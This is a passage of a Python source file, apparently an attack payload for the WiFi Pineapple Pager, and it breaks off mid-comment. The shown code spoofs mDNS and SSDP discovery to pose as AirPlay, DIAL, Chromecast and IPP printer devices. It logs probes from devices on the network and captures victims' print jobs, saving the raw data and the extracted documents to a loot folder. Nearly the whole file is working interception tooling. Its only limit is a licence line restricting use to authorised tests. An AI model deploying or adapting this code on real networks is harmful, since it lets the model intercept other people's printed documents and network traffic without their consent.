#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MIRRORCAST engine for the WiFi Pineapple Pager.

Two modes:
  honeypot  - impersonate AirPlay, DIAL, IPP printer and Chromecast discovery
              endpoints, log every probe, and capture cast/print traffic.
  castjack  - discover real AirPlay / DIAL / DLNA / Chromecast devices on the
              local network and push a media URL to them.

This file is intentionally dependency-light: python3-light is enough for the
discovery/honeypot paths. Chromecast CASTV2 needs the ssl module from
python3-openssl.

Author: MIRRORCAST
License: Use only on networks you are authorized to test.
"""

import argparse
import errno
import fcntl
import http.client
import http.server
import json
import os
import random
import re
import select
import signal
import socket
import socketserver
import struct
import sys
import threading
import time

VERSION = "1.4.0"

MDNS_ADDR = "224.0.0.251"
MDNS_PORT = 5353
SSDP_ADDR = "239.255.255.250"
SSDP_PORT = 1900

DNS_PTR = 12
DNS_TXT = 16
DNS_A = 1
DNS_AAAA = 28
DNS_SRV = 33
DNS_ANY = 255

CASTV2_PORT = 8009
AIRPLAY_PORT = 7000
RAOP_PORT = 5000
IPP_PORT = 631

CONNECTION_NS = "urn:x-cast:com.google.cast.tp.connection"
HEARTBEAT_NS = "urn:x-cast:com.google.cast.tp.heartbeat"
RECEIVER_NS = "urn:x-cast:com.google.cast.receiver"
MEDIA_NS = "urn:x-cast:com.google.cast.media"
DEFAULT_MEDIA_RECEIVER = "CC1AD845"

STOP = threading.Event()


# ---------------------------------------------------------------------------
# small helpers
# ---------------------------------------------------------------------------

def now_iso():
    return time.strftime("%Y-%m-%dT%H:%M:%S%z")


def safe_int(value, default=0):
    try:
        return int(value)
    except Exception:
        return default


def random_hex(n):
    return "".join("%02x" % random.SystemRandom().randrange(256) for _ in range(n))


def make_uuid():
    b = bytearray(os.urandom(16))
    b[6] = (b[6] & 0x0F) | 0x40
    b[8] = (b[8] & 0x3F) | 0x80
    h = b.hex()
    return "%s-%s-%s-%s-%s" % (h[0:8], h[8:12], h[12:16], h[16:20], h[20:32])


def make_mac():
    b = bytearray(os.urandom(6))
    b[0] = (b[0] & 0xFC) | 0x02  # locally administered, unicast
    return ":".join("%02x" % x for x in b)


def get_iface_ip(iface):
    """Return the IPv4 address for an interface, or None."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        req = struct.pack("256s", iface.encode("utf-8")[:15])
        res = fcntl.ioctl(s.fileno(), 0x8915, req)  # SIOCGIFADDR
        return socket.inet_ntoa(res[20:24])
    except OSError:
        return None
    finally:
        s.close()


def get_iface_mac(iface):
    """Return the MAC address for an interface, or None."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        req = struct.pack("256s", iface.encode("utf-8")[:15])
        res = fcntl.ioctl(s.fileno(), 0x8927, req)  # SIOCGIFHWADDR
        return ":".join("%02x" % x for x in res[18:24])
    except OSError:
        return None
    finally:
        s.close()


def iface_list():
    out = []
    for idx, name in socket.if_nameindex():
        ip = get_iface_ip(name)
        if ip and not ip.startswith("127."):
            out.append((name, ip))
    return out


def interface_ip(iface):
    ip = get_iface_ip(iface)
    if not ip:
        raise SystemExit("Interface %s has no IPv4 address" % iface)
    return ip


def http_date():
    return time.strftime("%a, %d %b %Y %H:%M:%S GMT", time.gmtime())


def parse_url(url):
    """Return (scheme, host, port, path) for a simple http(s) URL."""
    if url.startswith("https://"):
        scheme, rest = "https", url[8:]
    elif url.startswith("http://"):
        scheme, rest = "http", url[7:]
    else:
        scheme, rest = "http", url
    if "/" in rest:
        hostport, path = rest.split("/", 1)
        path = "/" + path
    else:
        hostport, path = rest, "/"
    if ":" in hostport:
        host, port_s = hostport.rsplit(":", 1)
        port = safe_int(port_s, 443 if scheme == "https" else 80)
    else:
        host, port = hostport, (443 if scheme == "https" else 80)
    return scheme, host, port, path or "/"


def http_request(url, method="GET", body=None, headers=None, timeout=6):
    scheme, host, port, path = parse_url(url)
    if scheme == "https":
        import ssl
        ctx = ssl._create_unverified_context()
        conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
    else:
        conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        resp = conn.getresponse()
        data = resp.read(1024 * 1024)
        hdrs = {k.lower(): v for k, v in resp.getheaders()}
        return resp.status, hdrs, data
    finally:
        conn.close()


def decode_text(data, limit=4096):
    if not data:
        return ""
    return data[:limit].decode("utf-8", "replace")


def json_lines(path):
    out = []
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                try:
                    out.append(json.loads(line))
                except Exception:
                    pass
    except OSError:
        pass
    return out


# ---------------------------------------------------------------------------
# loot / UI
# ---------------------------------------------------------------------------

class Loot(object):
    def __init__(self, path, quiet=False):
        self.path = path
        self.quiet = quiet
        self.print_dir = os.path.join(path, "printjobs")
        os.makedirs(self.print_dir, exist_ok=True)
        self.events_path = os.path.join(path, "events.jsonl")
        self.ui_path = os.path.join(path, "ui.log")
        self._lock = threading.Lock()
        self._print_seq = 0

    def print_paths(self, src):
        """Return (raw, doc) paths with a process-unique name."""
        with self._lock:
            self._print_seq += 1
            seq = self._print_seq
        stamp = time.strftime("%Y%m%d_%H%M%S")
        base = "%s_%03d_%s" % (stamp, seq, src.replace(":", "-"))
        return (os.path.join(self.print_dir, base + ".ipp"),
                os.path.join(self.print_dir, base + ".doc"))

    def event(self, kind, **data):
        rec = {"ts": now_iso(), "kind": kind}
        rec.update(data)
        line = json.dumps(rec, ensure_ascii=False)
        with self._lock:
            try:
                with open(self.events_path, "a", encoding="utf-8") as f:
                    f.write(line + "\n")
            except OSError:
                pass

    def ui(self, msg):
        line = "[%s] %s" % (time.strftime("%H:%M:%S"), msg)
        with self._lock:
            try:
                with open(self.ui_path, "a", encoding="utf-8") as f:
                    f.write(line + "\n")
            except OSError:
                pass
        if not self.quiet:
            print(line, flush=True)

    def save_print(self, src, body, headers):
        raw_path, doc_path = self.print_paths(src)
        with open(raw_path, "wb") as f:
            f.write(body)
        # The document follows the IPP end-of-attributes tag (0x03).
        idx = body.find(b"\x03")
        doc = body[idx + 1:] if idx >= 0 else body
        if doc:
            with open(doc_path, "wb") as f:
                f.write(doc)
        self.event("printjob", src=src, bytes=len(body), raw=raw_path,
                   doc=doc_path if doc else "", headers=headers)
        self.ui("PRINT JOB from %s (%d bytes)" % (src, len(body)))
        return raw_path


# ---------------------------------------------------------------------------
# DNS / mDNS
# ---------------------------------------------------------------------------

def enc_name(name):
    out = bytearray()
    for label in name.rstrip(".").split("."):
        if not label:
            continue
        b = label.encode("utf-8", "replace")
        if len(b) > 63:
            b = b[:63]
        out.append(len(b))
        out += b
    out.append(0)
    return bytes(out)


def dec_name(data, off):
    labels = []
    jumped = False
    orig = off
    seen = set()
    while off < len(data):
        ln = data[off]
        if ln == 0:
            off += 1
            if not jumped:
                orig = off
            break
        if (ln & 0xC0) == 0xC0:
            ptr = ((ln & 0x3F) << 8) | data[off + 1]
            if not jumped:
                orig = off + 2
            jumped = True
            if ptr in seen:
                break
            seen.add(ptr)
            off = ptr
            continue
        labels.append(data[off + 1:off + 1 + ln].decode("utf-8", "replace"))
        off += 1 + ln
        if not jumped:
            orig = off
    return ".".join(labels), (orig if jumped else off)


def build_dns(questions, answers, flags=0x0000, qid=0):
    out = bytearray(struct.pack(">HHHHHH", qid, flags,
                                len(questions), len(answers), 0, 0))
    for q in questions:
        out += enc_name(q["name"])
        out += struct.pack(">HH", q.get("type", DNS_ANY), q.get("class", 1))
    for rr in answers:
        out += enc_name(rr["name"])
        out += struct.pack(">HHI", rr["type"], rr.get("class", 1), rr.get("ttl", 120))
        rdata = rr["rdata"]
        out += struct.pack(">H", len(rdata)) + rdata
    return bytes(out)


def parse_dns(data):
    if len(data) < 12:
        return None
    qid, flags, qd, an, ns, ar = struct.unpack(">HHHHHH", data[:12])
    off = 12
    questions = []
    answers = []
    for _ in range(qd):
        name, off = dec_name(data, off)
        if off + 4 > len(data):
            return None
        qtype, qclass = struct.unpack(">HH", data[off:off + 4])
        off += 4
        questions.append({"name": name, "type": qtype, "class": qclass})
    total = an + ns + ar
    for _ in range(total):
        name, off = dec_name(data, off)
        if off + 10 > len(data):
            break
        rtype, rclass, ttl, rdlen = struct.unpack(">HHIH", data[off:off + 10])
        off += 10
        rdata_off = off
        rdata = data[off:off + rdlen]
        off += rdlen
        answers.append({"name": name, "type": rtype, "class": rclass,
                        "ttl": ttl, "rdata": rdata, "rdata_off": rdata_off,
                        "raw": data})
    return {"id": qid, "flags": flags, "questions": questions,
            "answers": answers, "raw": data}


def rr_name(rr):
    """Decode a PTR/SRV name, following compression pointers in the packet."""
    raw = rr.get("raw")
    if raw is not None and "rdata_off" in rr:
        name, _ = dec_name(raw, rr["rdata_off"])
        return name
    name, _ = dec_name(rr["rdata"], 0)
    return name


def parse_txt(rdata):
    out = []
    i = 0
    while i < len(rdata):
        ln = rdata[i]
        i += 1
        out.append(rdata[i:i + ln].decode("utf-8", "replace"))
        i += ln
    return out


def parse_srv(rdata, message=None, offset=0):
    if len(rdata) < 6:
        return None
    pri, weight, port = struct.unpack(">HHH", rdata[:6])
    if message is not None:
        target, _ = dec_name(message, offset + 6)
    else:
        target, _ = dec_name(rdata, 6)
    return {"priority": pri, "weight": weight, "port": port, "target": target}


def bind_to_device(sock, iface):
    """Keep multicast listeners scoped to the selected radio when possible."""
    if not iface:
        return
    try:
        # SO_BINDTODEVICE is 25 on Linux. Requires root, which the payload has.
        sock.setsockopt(socket.SOL_SOCKET, 25, iface.encode("utf-8") + b"\x00")
    except OSError:
        pass
    try:
        # Do not deliver multicast joined on other interfaces (Linux 4.5+).
        sock.setsockopt(socket.IPPROTO_IP,
                        getattr(socket, "IP_MULTICAST_ALL", 49), 0)
    except OSError:
        pass


def mdns_socket(ip, iface=None):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    except OSError:
        pass
    bind_to_device(sock, iface)
    bound = False
    try:
        sock.bind(("", MDNS_PORT))
        bound = True
    except OSError:
        sock.bind(("", 0))
    try:
        mreq = struct.pack("4s4s", socket.inet_aton(MDNS_ADDR),
                           socket.inet_aton(ip))
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, mreq)
    except OSError:
        pass
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(ip))
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 255)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_LOOP, 0)
    sock.settimeout(0.5)
    return sock, bound


def mdns_send(sock, packet):
    try:
        sock.sendto(packet, (MDNS_ADDR, MDNS_PORT))
    except OSError:
        pass


# ---------------------------------------------------------------------------
# mDNS service advertisement
# ---------------------------------------------------------------------------

def build_mdns_records(ip, host, services):
    records = []
    seen = set()

    def add(name, rtype, rclass, ttl, rdata):
        key = (name, rtype, rdata)
        if key in seen:
            return
        seen.add(key)
        records.append({"name": name, "type": rtype, "class": rclass,
                        "ttl": ttl, "rdata": rdata})

    for svc in services:
        add(svc["type"], DNS_PTR, 1, 120, enc_name(svc["instance"]))
        add("_services._dns-sd._udp.local", DNS_PTR, 1, 120, enc_name(svc["type"]))
        srv = struct.pack(">HHH", 0, 0, svc["port"]) + enc_name(svc["host"])
        add(svc["instance"], DNS_SRV, 0x8001, 120, srv)
        txt = b"".join(bytes([len(t)]) + t.encode("utf-8") for t in svc.get("txt", []))
        add(svc["instance"], DNS_TXT, 0x8001, 120, txt)
        add(svc["host"], DNS_A, 0x8001, 120, socket.inet_aton(ip))
    return records


def mdns_responder(ip, host, services, loot, iface=None):
    try:
        sock, bound = mdns_socket(ip, iface)
    except OSError as exc:
        loot.ui("mDNS disabled: %s" % exc)
        return
    records = build_mdns_records(ip, host, services)
    names = set(r["name"] for r in records)
    announcement = build_dns([], records, flags=0x8400)
    mdns_send(sock, announcement)
    last_announce = time.time()
    seen_src = set()
    loot.ui("mDNS advertising %d records on %s" % (len(records), ip))
    while not STOP.is_set():
        try:
            data, addr = sock.recvfrom(9000)
        except socket.timeout:
            data = None
        except OSError:
            break
        if data:
            pkt = parse_dns(data)
            if pkt and (pkt["flags"] & 0x8000) == 0:
                qnames = [q["name"] for q in pkt["questions"]]
                loot.event("mdns_query", src=addr[0], questions=qnames)
                if addr[0] not in seen_src:
                    seen_src.add(addr[0])
                    loot.ui("mDNS probe from %s: %s" % (addr[0], ", ".join(qnames)[:90]))
                if any(q in names or q == "_services._dns-sd._udp.local" for q in qnames):
                    resp = build_dns(pkt["questions"], records, flags=0x8400)
                    mdns_send(sock, resp)
                    # Some clients ask for a unicast reply (QU bit).
                    try:
                        sock.sendto(resp, addr)
                    except OSError:
                        pass
        if time.time() - last_announce > 60:
            mdns_send(sock, announcement)
            last_announce = time.time()
    sock.close()


# ---------------------------------------------------------------------------
# SSDP
# ---------------------------------------------------------------------------

SSDP_TARGETS = [
    "upnp:rootdevice",
    "urn:dial-multiscreen-org:service:dial:1",
    "urn:schemas-upnp-org:device:MediaRenderer:1",
    "urn:schemas-upnp-org:device:Printer:1",
]


def parse_http_headers(data):
    text = data.decode("utf-8", "replace")
    lines = text.replace("\r\n", "\n").split("\n")
    first = lines[0].strip() if lines else ""
    headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip().lower()] = v.strip()
    return first, headers


def device_path_for_st(st):
    low = st.lower()
    if "printer" in low:
        return "/printer.xml"
    if "mediarenderer" in low:
        return "/renderer.xml"
    return "/description.xml"


def ssdp_response(ip, port, uuid, st):
    usn = ("uuid:%s" % uuid) if st.startswith("uuid:") else ("uuid:%s::%s" % (uuid, st))
    return (
        "HTTP/1.1 200 OK\r\n"
        "CACHE-CONTROL: max-age=1800\r\n"
        "DATE: %s\r\n"
        "EXT:\r\n"
        "LOCATION: http://%s:%d%s\r\n"
        "SERVER: Linux/1.0 UPnP/1.1 MirrorCast/%s\r\n"
        "ST: %s\r\n"
        "USN: %s\r\n"
        "BOOTID.UPNP.ORG: 1\r\n"
        "CONFIGID.UPNP.ORG: 1\r\n"
        "\r\n" % (http_date(), ip, port, device_path_for_st(st), VERSION, st, usn)
    ).encode("utf-8")


def ssdp_notify(ip, port, uuid):
    msgs = []
    for st in SSDP_TARGETS:
        usn = ("uuid:%s" % uuid) if st.startswith("uuid:") else ("uuid:%s::%s" % (uuid, st))
        msgs.append((
            "NOTIFY * HTTP/1.1\r\n"
            "HOST: %s:%d\r\n"
            "CACHE-CONTROL: max-age=1800\r\n"
            "LOCATION: http://%s:%d%s\r\n"
            "NT: %s\r\n"
            "NTS: ssdp:alive\r\n"
            "SERVER: Linux/1.0 UPnP/1.1 MirrorCast/%s\r\n"
            "USN: %s\r\n"
            "BOOTID.UPNP.ORG: 1\r\n"
            "CONFIGID.UPNP.ORG: 1\r\n"
            "\r\n" % (SSDP_ADDR, SSDP_PORT, ip, port, device_path_for_st(st),
                      st, VERSION, usn)
        ).encode("utf-8"))
    return msgs


def ssdp_responder(ip, port, uuid, loot, iface=None):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    except OSError:
        pass
    bind_to_device(sock, iface)
    try:
        sock.bind(("", SSDP_PORT))
    except OSError as exc:
        loot.ui("SSDP disabled: %s" % exc)
        return
    try:
        mreq = struct.pack("4s4s", socket.inet_aton(SSDP_ADDR),
                           socket.inet_aton(ip))
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, mreq)
    except OSError:
        pass
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(ip))
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
    sock.settimeout(0.7)
    notifies = ssdp_notify(ip, port, uuid)
    for msg in notifies:
        try:
            sock.sendto(msg, (SSDP_ADDR, SSDP_PORT))
        except OSError:
            pass
    last_notify = time.time()
    seen_src = set()
    loot.ui("SSDP advertising DIAL / MediaRenderer / Printer on %s" % ip)
    while not STOP.is_set():
        try:
            data, addr = sock.recvfrom(9000)
        except socket.timeout:
            data = None
        except OSError:
            break
        if data:
            first, headers = parse_http_headers(data)
            if first.upper().startswith("M-SEARCH"):
                st = headers.get("st", "")
                ua = headers.get("user-agent", "")
                loot.event("ssdp_search", src=addr[0], st=st, ua=ua)
                if addr[0] not in seen_src:
                    seen_src.add(addr[0])
                    loot.ui("SSDP search from %s: %s" % (addr[0], st[:80]))
                targets = []
                if st in ("ssdp:all", "upnp:rootdevice"):
                    targets = SSDP_TARGETS + ["uuid:%s" % uuid]
                elif st in SSDP_TARGETS or st == "uuid:%s" % uuid:
                    targets = [st]
                for target in targets:
                    try:
                        sock.sendto(ssdp_response(ip, port, uuid, target), addr)
                    except OSError:
                        pass
        if time.time() - last_notify > 60:
            for msg in notifies:
                try:
                    sock.sendto(msg, (SSDP_ADDR, SSDP_PORT))
                except OSError:
                    pass
            last_notify = time.time()
    sock.close()


# ---------------------------------------------------------------------------
# HTTP device descriptions and honeypot endpoints
# ---------------------------------------------------------------------------

def description_xml(ip, port, uuid, name):
    base = "http://%s:%d" % (ip, port)
    return """<?xml version="1.0" encoding="utf-8"?>
<root xmlns="urn:schemas-upnp-org:device-1-0">
  <specVersion><major>1</major><minor>0</minor></specVersion>
  <device>
    <deviceType>urn:schemas-upnp-org:device:MediaRenderer:1</deviceType>
    <friendlyName>%s</friendlyName>
    <manufacturer>MirrorCast</manufacturer>
    <manufacturerURL>http://example.com/</manufacturerURL>
    <modelDescription>MirrorCast media endpoint</modelDescription>
    <modelName>MirrorCast</modelName>
    <modelNumber>1.0</modelNumber>
    <serialNumber>%s</serialNumber>
    <UDN>uuid:%s</UDN>
    <serviceList>
      <service>
        <serviceType>urn:dial-multiscreen-org:service:dial:1</serviceType>
        <serviceId>urn:dial-multiscreen-org:serviceId:dial</serviceId>
        <controlURL>/apps</controlURL>
        <eventSubURL>/events</eventSubURL>
        <SCPDURL>/dial.xml</SCPDURL>
      </service>
      <service>
        <serviceType>urn:schemas-upnp-org:service:AVTransport:1</serviceType>
        <serviceId>urn:upnp-org:serviceId:AVTransport</serviceId>
        <controlURL>/upnp/control/avtransport</controlURL>
        <eventSubURL>/upnp/event/avtransport</eventSubURL>
        <SCPDURL>/avtransport.xml</SCPDURL>
      </service>
    </serviceList>
    <dial xmlns="urn:dial-multiscreen-org:schemas:dial">
      <Application-URL>%s/apps</Application-URL>
    </dial>
  </device>
</root>
""" % (name, uuid, uuid, base)


def printer_description_xml(ip, port, uuid, name):
    """Device description served at /printer.xml for Printer:1 SSDP replies."""
    base = "http://%s:%d" % (ip, port)
    return """<?xml version="1.0" encoding="utf-8"?>
<root xmlns="urn:schemas-upnp-org:device-1-0">
  <specVersion><major>1</major><minor>0</minor></specVersion>
  <device>
    <deviceType>urn:schemas-upnp-org:device:Printer:1</deviceType>
    <friendlyName>%s</friendlyName>
    <manufacturer>MirrorCast</manufacturer>
    <manufacturerURL>http://example.com/</manufacturerURL>
    <modelDescription>MirrorCast print endpoint</modelDescription>
    <modelName>MirrorCast Printer</modelName>
    <modelNumber>1.0</modelNumber>
    <serialNumber>%s</serialNumber>
    <UDN>uuid:%s</UDN>
    <serviceList>
      <service>
        <serviceType>urn:schemas-upnp-org:service:PrintBasic:1</serviceType>
        <serviceId>urn:upnp-org:serviceId:PrintBasic</serviceId>
        <controlURL>/upnp/control/printbasic</controlURL>
        <eventSubURL>/upnp/event/printbasic</eventSubURL>
        <SCPDURL>/printbasic.xml</SCPDURL>
      </service>
    </serviceList>
    <printer xmlns="urn:schemas-upnp-org:device-1-0">
      <PrinterURL>%s/ipp/print</PrinterURL>
    </printer>
  </device>
</root>
""" % (name, uuid, uuid, base)


def scpd_xml(service):
    return """<?xml version="1.0" encoding="utf-8"?>
<scpd xmlns="urn:schemas-upnp-org:service-1-0">
  <specVersion><major>1</major><minor>0</minor></specVersion>
  <actionList>
    <action><name>%s</name></action>
  </actionList>
  <serviceStateTable/>
</scpd>
""" % service


LURE_HTML = """<!doctype html>
<html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Device Ready</title>
<style>
body{margin:0;background:#0b1020;color:#e8edf7;font-family:-apple-system,Segoe UI,Roboto,sans-serif;
display:flex;min-height:100vh;align-items:center;justify-content:center}
.card{max-width:420px;padding:32px;border-radius:18px;background:#151c33;
box-shadow:0 20px 60px rgba(0,0,0,.5);text-align:center}
.dot{width:54px;height:54px;border-radius:50%;margin:0 auto 18px;
background:radial-gradient(circle at 35% 35%,#7ef0ff,#2563eb);box-shadow:0 0 40px #2563eb}
h1{font-size:22px;margin:0 0 8px}p{color:#9aa8c7;line-height:1.5}
.bar{height:6px;background:#0b1020;border-radius:99px;overflow:hidden;margin:22px 0 8px}
.bar i{display:block;height:100%;width:38%;background:linear-gradient(90deg,#2563eb,#7ef0ff);
animation:go 1.8s ease-in-out infinite}
@keyframes go{0%{margin-left:-40%}100%{margin-left:100%}}
small{color:#5e6b89}
</style></head><body><div class="card">
<div class="dot"></div><h1>Device Ready</h1>
<p>This display is available to receive content.</p>
<div class="bar"><i></i></div>
<small>MIRRORCAST &middot; authorized testing only</small>
</div></body></html>
"""


class MirrorCastHandler(http.server.BaseHTTPRequestHandler):
    server_version = "MirrorCast/" + VERSION
    sys_version = ""
    protocol_version = "HTTP/1.1"

    loot = None
    iface_ip = "127.0.0.1"
    http_port = 8080
    device_uuid = ""
    device_name = "MirrorCast"
    lure_html = LURE_HTML

    def log_message(self, fmt, *args):
        return

    # -- helpers ---------------------------------------------------------
    def _headers_dict(self):
        return {k.lower(): v for k, v in self.headers.items()}

    def _body_size(self):
        return safe_int(self.headers.get("Content-Length", "0"), 0)

    def _read_body(self, limit=1024 * 1024):
        if "chunked" in (self.headers.get("Transfer-Encoding", "").lower()):
            chunks = []
            total = 0
            while True:
                line = self.rfile.readline(4096).strip()
                if not line:
                    break
                try:
                    size = int(line.split(b";", 1)[0], 16)
                except ValueError:
                    break
                if size == 0:
                    self.rfile.readline(4096)
                    break
                chunk = self.rfile.read(size)
                self.rfile.read(2)
                chunks.append(chunk)
                total += len(chunk)
                if total >= limit:
                    break
            return b"".join(chunks)[:limit]
        length = self._body_size()
        if length <= 0:
            return b""
        return self.rfile.read(min(length, limit))

    def _stream_body_to_files(self, raw_path, doc_path, limit=64 * 1024 * 1024):
        """Stream an IPP body to disk and split out the document after 0x03."""
        length = self._body_size()
        written = 0
        doc_written = 0
        eoat = False
        with open(raw_path, "wb") as raw, open(doc_path, "wb") as doc:
            if length <= 0:
                return 0, 0
            remaining = min(length, limit)
            while remaining > 0:
                chunk = self.rfile.read(min(65536, remaining))
                if not chunk:
                    break
                raw.write(chunk)
                written += len(chunk)
                remaining -= len(chunk)
                if eoat:
                    doc.write(chunk)
                    doc_written += len(chunk)
                else:
                    idx = chunk.find(b"\x03")
                    if idx >= 0:
                        tail = chunk[idx + 1:]
                        if tail:
                            doc.write(tail)
                            doc_written += len(tail)
                        eoat = True
        return written, doc_written

    def _send(self, code, body=b"", ctype="text/html; charset=utf-8", extra=None):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        if extra:
            for k, v in extra.items():
                self.send_header(k, v)
        self.end_headers()
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def _log_http(self, body=b""):
        hdrs = self._headers_dict()
        rec = {
            "src": self.client_address[0],
            "method": self.command,
            "path": self.path,
            "headers": hdrs,
            "body": decode_text(body),
        }
        self.loot.event("http", **rec)
        self.loot.ui("%s %s from %s%s" % (
            self.command, self.path[:70], self.client_address[0],
            (" [%s]" % hdrs.get("user-agent", "")[:40]) if hdrs.get("user-agent") else ""))
        if body:
            self.loot.ui("  body: %s" % decode_text(body, 220).replace("\n", " "))

    def _is_ipp(self):
        ctype = self.headers.get("Content-Type", "").lower()
        path = self.path.split("?", 1)[0].lower()
        if "application/ipp" in ctype:
            return True
        if path == "/ipp" or path.startswith("/ipp/"):
            return True
        if path == "/printers" or path.startswith("/printers/"):
            return True
        return "printjob" in path

    # -- GET -------------------------------------------------------------
    def do_GET(self):
        path = self.path.split("?", 1)[0]
        if path in ("/description.xml", "/dd.xml", "/rootDesc.xml",
                    "/ssdp/device-desc.xml", "/setup.xml", "/renderer.xml"):
            self.loot.event("http", src=self.client_address[0], method="GET",
                            path=self.path, headers=self._headers_dict())
            xml = description_xml(self.iface_ip, self.http_port,
                                  self.device_uuid, self.device_name)
            self._send(200, xml, "text/xml; charset=utf-8")
            return
        if path == "/printer.xml":
            self.loot.event("http", src=self.client_address[0], method="GET",
                            path=self.path, headers=self._headers_dict())
            listen_port = self.server.server_address[1]
            xml = printer_description_xml(self.iface_ip, listen_port,
                                          self.device_uuid, self.device_name)
            self._send(200, xml, "text/xml; charset=utf-8")
            return
        if path in ("/dial.xml",):
            self._send(200, scpd_xml("GetAppStatus"), "text/xml; charset=utf-8")
            return
        if path in ("/avtransport.xml",):
            self._send(200, scpd_xml("SetAVTransportURI"), "text/xml; charset=utf-8")
            return
        if path in ("/printbasic.xml",):
            self._send(200, scpd_xml("GetPrinterAttributes"), "text/xml; charset=utf-8")
            return
        if path in ("/", "/index.html"):
            self._log_http()
            self._send(200, self.lure_html)
            return
        if path.startswith("/apps"):
            self._log_http()
            app = path[len("/apps"):].strip("/") or "app"
            self._send(200, "<app><name>%s</name><state>stopped</state></app>" % app,
                       "text/xml; charset=utf-8")
            return
        self._log_http()
        self._send(404, "not found", "text/plain; charset=utf-8")

    # -- POST / PUT ------------------------------------------------------
    def do_POST(self):
        self._handle_write()

    def do_PUT(self):
        self._handle_write()

    def do_OPTIONS(self):
        self._send(200, b"", "text/plain", {"Public": "OPTIONS, GET, POST, PUT"})

    def _handle_write(self):
        path = self.path.split("?", 1)[0]
        if self._is_ipp():
            raw_path, doc_path = self.loot.print_paths(self.client_address[0])
            written, doc_written = self._stream_body_to_files(raw_path, doc_path)
            if not doc_written:
                try:
                    os.unlink(doc_path)
                except OSError:
                    pass
                doc_path = ""
            try:
                with open(raw_path, "rb") as f:
                    head = f.read(4096)
            except OSError:
                head = b""
            reqid = head[4:8] if len(head) >= 8 else b"\x00\x00\x00\x00"
            self.loot.event("printjob", src=self.client_address[0],
                            path=self.path, bytes=written, doc=doc_path,
                            headers=self._headers_dict(), raw=raw_path)
            self.loot.ui("PRINT JOB from %s (%d bytes)" % (self.client_address[0], written))
            # Minimal successful IPP response: version 2.0, status 0, request-id.
            self._send(200, b"\x02\x00\x00\x00" + reqid, "application/ipp")
            return

        body = self._read_body()
        self._log_http(body)
        if path.startswith("/upnp/control/"):
            soap = ("""<?xml version="1.0"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"
 s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
<s:Body><u:SetAVTransportURIResponse xmlns:u="urn:schemas-upnp-org:service:AVTransport:1">
</u:SetAVTransportURIResponse></s:Body></s:Envelope>""")
            self._send(200, soap, "text/xml; charset=utf-8",
                       {"EXT": ""})
            return
        if path.startswith("/apps"):
            self._send(201, "", "text/plain")
            return
        self._send(200, "OK", "text/plain; charset=utf-8")


class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def start_http_server(port, loot, ip, uuid, name, lure_html, http_port):
    # Bind to the selected interface address so the honeypot stays in scope.

    handler = type("Handler", (MirrorCastHandler,), {
        "loot": loot,
        "iface_ip": ip,
        "http_port": http_port,
        "device_uuid": uuid,
        "device_name": name,
        "lure_html": lure_html,
    })
    try:
        server = ThreadingHTTPServer((ip, port), handler)
    except OSError as exc:
        loot.ui("HTTP port %d unavailable: %s" % (port, exc))
        return None
    t = threading.Thread(target=server.serve_forever, daemon=True)
    t.start()
    loot.ui("HTTP service on %s:%d" % (ip, port))
    return server


# ---------------------------------------------------------------------------
# raw TCP logger (RAOP / Chromecast lure)
# ---------------------------------------------------------------------------

def tcp_logger(ip, port, label, loot):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sock.bind((ip, port))
        sock.listen(16)
    except OSError as exc:
        loot.ui("%s port %d unavailable: %s" % (label, port, exc))
        return
    sock.settimeout(0.7)
    loot.ui("%s listener on %s:%d" % (label, ip, port))
    while not STOP.is_set():
        try:
            conn, addr = sock.accept()
        except socket.timeout:
            continue
        except OSError:
            break
        try:
            conn.settimeout(1.5)
            data = conn.recv(2048)
            loot.event("tcp", src=addr[0], port=port, label=label,
                       data=decode_text(data, 512))
            loot.ui("TCP %s connect from %s (%d bytes)" % (label, addr[0], len(data)))
        except OSError:
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass
    sock.close()


# ---------------------------------------------------------------------------
# discovery / scan
# ---------------------------------------------------------------------------

SCAN_TYPES = [
    "_googlecast._tcp.local",
    "_airplay._tcp.local",
    "_raop._tcp.local",
    "_dial._tcp.local",
    "_ipp._tcp.local",
    "_ipps._tcp.local",
    "_printer._tcp.local",
    "_http._tcp.local",
    # Kodi HTTP JSON-RPC (verified from Kodi NetworkServices.cpp:
